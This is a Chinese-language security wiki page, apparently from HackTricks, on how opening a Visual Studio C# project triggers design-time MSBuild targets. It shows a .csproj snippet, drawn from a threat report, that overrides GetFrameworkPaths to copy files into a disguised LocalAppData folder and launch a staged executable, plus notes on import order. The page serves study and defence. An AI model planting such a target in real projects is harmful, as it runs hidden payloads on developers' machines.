# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>Visual Studio 项目设计时 MSBuild 执行

{{#include ../banners/hacktricks-training.md}}

在 Visual Studio 中打开 C# 项目并非被动读取。其设计时构建会调用命名的 MSBuild 目标，以在开发者选择“生成”或“运行”**之前**初始化 IntelliSense、引用和调试。`GetFrameworkPaths` 就是这些目标之一。重新定义该目标的项目可以在项目加载时，将代码以当前用户上下文执行，而无需用户另行点击载荷。<sup>[[1]](#references)[[2]](#references)</sup>

据报告，该项目声明了资源文件，然后在替代目标中使用 `MakeDir`、`Copy` 和 `Exec` 来暂存并启动同目录下的载荷。这个缩略摘录保留了源文件图 6 所示的执行路径；它应放在 `.csproj` 文件中，而非独立的 XML 文件中。<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**导入顺序很重要**：MSBuild 使用目标的*最后一个*定义。项目文件中编写的目标不一定会替换 Microsoft 目标，因为后续导入可能会重新定义它。使用 `<Project Sdk="...">` 的 SDK 样式项目会在项目正文之后隐式导入 SDK 目标，因此应检查求值后的导入顺序，而不要假设这个确切的覆盖方式在所有项目中都有效。`MSBuild.exe -preprocess:expanded.xml project.csproj` 会展开导入内容，但不会生成项目，因此有助于定位生效的目标定义。<sup>[[3]](#references)[[4]](#references)</sup>

这是开发者项目执行面，不是 VSIX 扩展安装，本身也不会导致权限提升。如果暂存的可执行文件使用了恶意的相邻 `.exe.config` 或 DLL，请继续阅读 [AppDomainManager 劫持与 DLL 侧加载](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/)。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Unit 42 - Blinder Tunnel 活动以伊拉克基础设施为目标](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Visual Studio 集成（MSBuild）](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - MSBuild 目标](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - MSBuild 命令行参考](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
